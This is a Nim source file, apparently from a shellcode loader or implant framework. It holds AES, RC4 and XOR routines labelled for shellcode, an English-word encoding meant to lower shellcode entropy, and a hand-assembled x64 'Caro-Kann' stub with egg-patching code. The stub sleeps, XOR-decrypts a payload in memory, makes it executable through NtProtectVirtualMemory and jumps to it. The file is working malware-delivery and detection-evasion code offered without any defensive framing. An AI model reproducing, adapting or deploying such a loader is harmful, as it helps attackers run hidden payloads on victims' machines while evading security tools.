#═══════════════════════════════════════════════════════════════
# CRYPTO (AES-256-CTR)
#═══════════════════════════════════════════════════════════════

proc aesDecrypt(encrypted: seq[byte], key: array[32, byte], iv: array[16, byte]): seq[byte] =
  var ctx: CTR[aes256]
  ctx.init(key, iv)
  result = newSeq[byte](encrypted.len)
  ctx.decrypt(encrypted, result)
  ctx.clear()

proc aesEncrypt(data: seq[byte], key: array[32, byte], iv: array[16, byte]): seq[byte] =
  var ctx: CTR[aes256]
  ctx.init(key, iv)
  result = newSeq[byte](data.len)
  ctx.encrypt(data, result)
  ctx.clear()

#═══════════════════════════════════════════════════════════════
# RC4 ENCRYPTION/DECRYPTION (for shellcode)
#═══════════════════════════════════════════════════════════════

proc rc4Encrypt(data: seq[byte], key: seq[byte]): seq[byte] =
  # RC4 stream cipher - same function for encrypt/decrypt
  var s: array[256, byte]
  var i, j: int = 0

  # Key-scheduling algorithm (KSA)
  for i in 0..255:
    s[i] = byte(i)

  j = 0
  for i in 0..255:
    j = (j + int(s[i]) + int(key[i mod key.len])) mod 256
    swap(s[i], s[j])

  # Pseudo-random generation algorithm (PRGA)
  result = newSeq[byte](data.len)
  i = 0
  j = 0
  for k in 0..<data.len:
    i = (i + 1) mod 256
    j = (j + int(s[i])) mod 256
    swap(s[i], s[j])
    let t = (int(s[i]) + int(s[j])) mod 256
    result[k] = data[k] xor s[t]

proc rc4Decrypt(data: seq[byte], key: seq[byte]): seq[byte] =
  # RC4 is symmetric
  result = rc4Encrypt(data, key)

#═══════════════════════════════════════════════════════════════
# XOR ENCRYPTION/DECRYPTION (for shellcode - different from Caro-Kann)
#═══════════════════════════════════════════════════════════════

proc xorShellcodeEncrypt(data: seq[byte], key: seq[byte]): seq[byte] =
  # Simple XOR cipher with multi-byte key
  result = newSeq[byte](data.len)
  for i in 0..<data.len:
    result[i] = data[i] xor key[i mod key.len]

proc xorShellcodeDecrypt(data: seq[byte], key: seq[byte]): seq[byte] =
  # XOR is symmetric
  result = xorShellcodeEncrypt(data, key)

#═══════════════════════════════════════════════════════════════
# XOR ENCRYPTION/DECRYPTION (for Caro-Kann with uint32 key)
#═══════════════════════════════════════════════════════════════

proc xorEncrypt(data: seq[byte], key: uint32): seq[byte] =
  # XOR cipher with uint32 key (used by Caro-Kann)
  # Rotates through the 4 bytes of the key
  result = newSeq[byte](data.len)
  for i in 0..<data.len:
    result[i] = data[i] xor byte((key shr ((i mod 4) * 8)) and 0xFF)

proc xorDecrypt(data: seq[byte], key: uint32): seq[byte] =
  # XOR is symmetric
  result = xorEncrypt(data, key)

#═══════════════════════════════════════════════════════════════
# WORD ENCODING (for shellcode entropy reduction)
#═══════════════════════════════════════════════════════════════

# 16 words for nibble encoding (0x0 to 0xF)
# Each byte encoded as 2 words: high nibble + low nibble
# This is lossless and only needs 16 words
const WORD_LIST = [
  "the", "be", "to", "of", "and", "a", "in", "that",
  "have", "it", "for", "not", "on", "with", "he", "as"
]

proc wordEncode(data: seq[byte]): string =
  # Encode bytes as English words using nibble encoding
  # Each byte = 2 words (high nibble + low nibble)
  var words: seq[string] = @[]
  for b in data:
    let highNibble = (b shr 4) and 0x0F  # Upper 4 bits
    let lowNibble = b and 0x0F            # Lower 4 bits
    words.add(WORD_LIST[highNibble])
    words.add(WORD_LIST[lowNibble])
  result = words.join(" ")

proc wordDecode(encoded: string): seq[byte] =
  # Decode English words back to bytes using nibble encoding
  let words = encoded.split(" ")
  result = newSeq[byte](words.len div 2)

  var byteIdx = 0
  var i = 0
  while i < words.len - 1:
    # Find high nibble
    var highNibble: byte = 0
    for j, w in WORD_LIST:
      if w == words[i]:
        highNibble = byte(j)
        break

    # Find low nibble
    var lowNibble: byte = 0
    for j, w in WORD_LIST:
      if w == words[i + 1]:
        lowNibble = byte(j)
        break

    # Combine nibbles into byte
    result[byteIdx] = (highNibble shl 4) or lowNibble
    inc byteIdx
    i += 2

proc generateRandomBytes(size: int): seq[byte] =
  result = newSeq[byte](size)
  for i in 0..<size:
    result[i] = byte(rand(255))

# XOR encryption/decryption (for Caro-Kann - different from shellcode XOR above)
when USE_CARO_KANN:
  # Stub generator for Caro-Kann (used by both static and XOR modes)
  proc generateSimpleStub(): seq[byte] =
    ## Generate stub with NtProtectVirtualMemory to change RW->RX before execution
    ## Based on static decryptprotect.bin implementation
    result = @[]

    # Prologue (fiber entry point with extra stack space for locals)
    result.add 0x57'u8  # push rdi
    result.add 0x48'u8; result.add 0x89'u8; result.add 0xE7'u8  # mov rdi, rsp
    result.add 0x48'u8; result.add 0x83'u8; result.add 0xE4'u8; result.add 0xF0'u8  # and rsp, -16
    result.add 0x48'u8; result.add 0x83'u8; result.add 0xEC'u8; result.add 0x60'u8  # sub rsp, 0x60

    # Sleep before decryption (like static stub does)
    # Load Sleep function address (Egg 6: 0x22 x 8)
    # mov r14, Sleep_addr
    result.add 0x49'u8; result.add 0xBE'u8
    for i in 0..7: result.add 0x22'u8  # Egg 6 marker
    # mov ecx, 10000 (0x2710 ms = 10 seconds)
    result.add 0xB9'u8
    result.add 0x10'u8; result.add 0x27'u8; result.add 0x00'u8; result.add 0x00'u8
    # call r14
    result.add 0x41'u8; result.add 0xFF'u8; result.add 0xD6'u8

    # mov rbx, shellcode_addr (Egg 1: 0x88 x 6)
    result.add 0x48'u8; result.add 0xBB'u8
    for i in 0..5: result.add 0x88'u8
    result.add 0x00'u8; result.add 0x00'u8

    # Save original base address BEFORE XOR loop modifies rbx
    # mov [rsp+0x40], rbx
    result.add 0x48'u8; result.add 0x89'u8; result.add 0x5C'u8; result.add 0x24'u8; result.add 0x40'u8

    # mov r11d, size (Egg 3: 0xDE 0xAD 0x10 0xAF)
    result.add 0x41'u8; result.add 0xBB'u8
    result.add 0xDE'u8; result.add 0xAD'u8; result.add 0x10'u8; result.add 0xAF'u8

    # Save size directly at [rsp+0x48] (let VirtualProtect handle page alignment)
    # mov [rsp+0x48], r11
    result.add 0x4C'u8; result.add 0x89'u8; result.add 0x5C'u8; result.add 0x24'u8; result.add 0x48'u8

    # mov r12d, xor_key (Egg 4: 0x14 0xFF 0x13 0xDE)
    result.add 0x41'u8; result.add 0xBC'u8
    result.add 0x14'u8; result.add 0xFF'u8; result.add 0x13'u8; result.add 0xDE'u8

    # XOR loop (rbx gets modified here, but we saved original at [rsp+0x40])
    # xor [rbx], r12d
    result.add 0x44'u8; result.add 0x31'u8; result.add 0x23'u8
    # add rbx, 4
    result.add 0x48'u8; result.add 0x83'u8; result.add 0xC3'u8; result.add 0x04'u8
    # sub r11d, 4
    result.add 0x41'u8; result.add 0x83'u8; result.add 0xEB'u8; result.add 0x04'u8
    # jne -13
    result.add 0x75'u8; result.add 0xF3'u8

    # Load NtProtectVirtualMemory syscall stub address (Egg 5: 0x11 x 8)
    # mov r13, syscall_stub_addr (save in r13 like static stub uses r12)
    result.add 0x49'u8; result.add 0xBD'u8
    for i in 0..7: result.add 0x11'u8  # Egg 5 marker

    # Set up NtProtectVirtualMemory parameters
    # mov rcx, -1 (current process)
    result.add 0x48'u8; result.add 0xC7'u8; result.add 0xC1'u8
    result.add 0xFF'u8; result.add 0xFF'u8; result.add 0xFF'u8; result.add 0xFF'u8
    # lea rdx, [rsp+0x40] (pointer to BaseAddress we saved earlier)
    result.add 0x48'u8; result.add 0x8D'u8; result.add 0x54'u8; result.add 0x24'u8; result.add 0x40'u8
    # lea r8, [rsp+0x48] (pointer to RegionSize with page alignment)
    result.add 0x4C'u8; result.add 0x8D'u8; result.add 0x44'u8; result.add 0x24'u8; result.add 0x48'u8
    # mov r9d, 0x20 (PAGE_EXECUTE_READ)
    result.add 0x41'u8; result.add 0xB9'u8
    result.add 0x20'u8; result.add 0x00'u8; result.add 0x00'u8; result.add 0x00'u8
    # lea rax, [rsp+0x50] (OldProtect)
    result.add 0x48'u8; result.add 0x8D'u8; result.add 0x44'u8; result.add 0x24'u8; result.add 0x50'u8
    # mov [rsp+0x20], rax (5th param on stack after shadow space)
    result.add 0x48'u8; result.add 0x89'u8; result.add 0x44'u8; result.add 0x24'u8; result.add 0x20'u8

    # Call NtProtectVirtualMemory
    # call r13
    result.add 0x41'u8; result.add 0xFF'u8; result.add 0xD5'u8

    # Jump to shellcode (Egg 2: mov r10, addr; jmp r10)
    result.add 0x49'u8; result.add 0xBA'u8
    for i in 0..7: result.add 0x00'u8
    result.add 0x41'u8; result.add 0xFF'u8; result.add 0xE2'u8

    # Pad with NOPs
    while result.len < 256:
      result.add 0x90'u8

  # Load Caro-Kann decryptor stub (static only)
  proc loadCaroKannStub(): seq[byte] =
    ## Loads static Caro-Kann decryptor stub from decryptprotect.bin
    ## Used by --caro-kann (static stub) mode
    const stubPath = "decryptprotect.bin"
    try:
      let stubData = readFile(stubPath)
      result = newSeq[byte](stubData.len)
      for i in 0..<stubData.len:
        result[i] = byte(stubData[i])
    except:
      when defined(VERBOSE):
        echo &"[!] Failed to load Caro-Kann stub from {stubPath}"
      quit(1)

  proc patchCaroKannStub(stub: var seq[byte], shellcodeAddr: pointer, shellcodeSize: int, xorKey: uint32, jumpAddr: pointer = nil) =
    ## Patches the four eggs in the Caro-Kann stub
    ## Egg 1: 0x88 x 6 = shellcode address (for decryption)
    ## Egg 2: 0x49 0xBA 0x00... 0x41 0xFF 0xE2 = jump address (where to jump after decrypt)
    ## Egg 3: 0xDE 0xAD 0x10 0xAF = shellcode length (DWORD)
    ## Egg 4: 0x14 0xFF 0x13 0xDE = XOR decryption key (DWORD)
    ## jumpAddr: Optional separate jump target (for CoE wrapper), defaults to shellcodeAddr if nil

    when defined(VERBOSE):
      echo &"[*] Patching Caro-Kann stub eggs with shellcode address: {cast[uint64](shellcodeAddr):#x}"

    # Find and patch Egg 1: 0x88 x 6
    var eggIndex = 0
    for i in 0..<(stub.len - 5):
      if stub[i] == 0x88 and stub[i+1] == 0x88 and stub[i+2] == 0x88 and
         stub[i+3] == 0x88 and stub[i+4] == 0x88 and stub[i+5] == 0x88:
        eggIndex = i
        when defined(VERBOSE):
          echo &"[*] Found Egg 1 (shellcode addr) at index: {i}"
        break

    if eggIndex > 0:
      copyMem(unsafeAddr stub[eggIndex], unsafeAddr shellcodeAddr, 8)
      when defined(VERBOSE):
        echo "[+] Patched Egg 1 with shellcode address"

    # Find and patch Egg 2: 0x49 0xBA 0x00 x 8 0x41 0xFF 0xE2 (mov r10, addr; jmp r10)
    eggIndex = 0
    for i in 0..<(stub.len - 12):
      if stub[i] == 0x49 and stub[i+1] == 0xBA and
         stub[i+2] == 0x00 and stub[i+3] == 0x00 and stub[i+4] == 0x00 and
         stub[i+5] == 0x00 and stub[i+6] == 0x00 and stub[i+7] == 0x00 and
         stub[i+8] == 0x00 and stub[i+9] == 0x00 and
         stub[i+10] == 0x41 and stub[i+11] == 0xFF and stub[i+12] == 0xE2:
        eggIndex = i + 2  # 0x00 bytes start at position +2
        when defined(VERBOSE):
          echo &"[*] Found Egg 2 (jump addr) at index: {i}"
        break

    if eggIndex > 0:
      # Use separate jump address if provided (for CoE wrapper), else use shellcode address
      let actualJumpAddr = if jumpAddr != nil: jumpAddr else: shellcodeAddr
      copyMem(unsafeAddr stub[eggIndex], unsafeAddr actualJumpAddr, 8)
      when defined(VERBOSE):
        if jumpAddr != nil:
          echo &"[+] Patched Egg 2 with CoE wrapper address: {cast[uint64](jumpAddr):#x}"
        else:
          echo "[+] Patched Egg 2 with jump address (shellcode)"

    # Find and patch Egg 3: 0xDE 0xAD 0x10 0xAF (shellcode length as DWORD)
    eggIndex = 0
    for i in 0..<(stub.len - 3):
      if stub[i] == 0xDE and stub[i+1] == 0xAD and
         stub[i+2] == 0x10 and stub[i+3] == 0xAF:
        eggIndex = i
        when defined(VERBOSE):
          echo &"[*] Found Egg 3 (shellcode size) at index: {i}"
        break

    if eggIndex > 0:
      var size32: uint32 = cast[uint32](shellcodeSize)
      copyMem(unsafeAddr stub[eggIndex], unsafeAddr size32, 4)
      when defined(VERBOSE):
        echo &"[+] Patched Egg 3 with shellcode size: {shellcodeSize}"

    # Find and patch Egg 4: 0x14 0xFF 0x13 0xDE (XOR key as DWORD)
    eggIndex = 0
    for i in 0..<(stub.len - 3):
      if stub[i] == 0x14 and stub[i+1] == 0xFF and
         stub[i+2] == 0x13 and stub[i+3] == 0xDE:
        eggIndex = i
        when defined(VERBOSE):
          echo &"[*] Found Egg 4 (XOR key) at index: {i}"
        break

    if eggIndex > 0:
      copyMem(unsafeAddr stub[eggIndex], unsafeAddr xorKey, 4)
      when defined(VERBOSE):
        echo &"[+] Patched Egg 4 with XOR key: {xorKey:#x}"
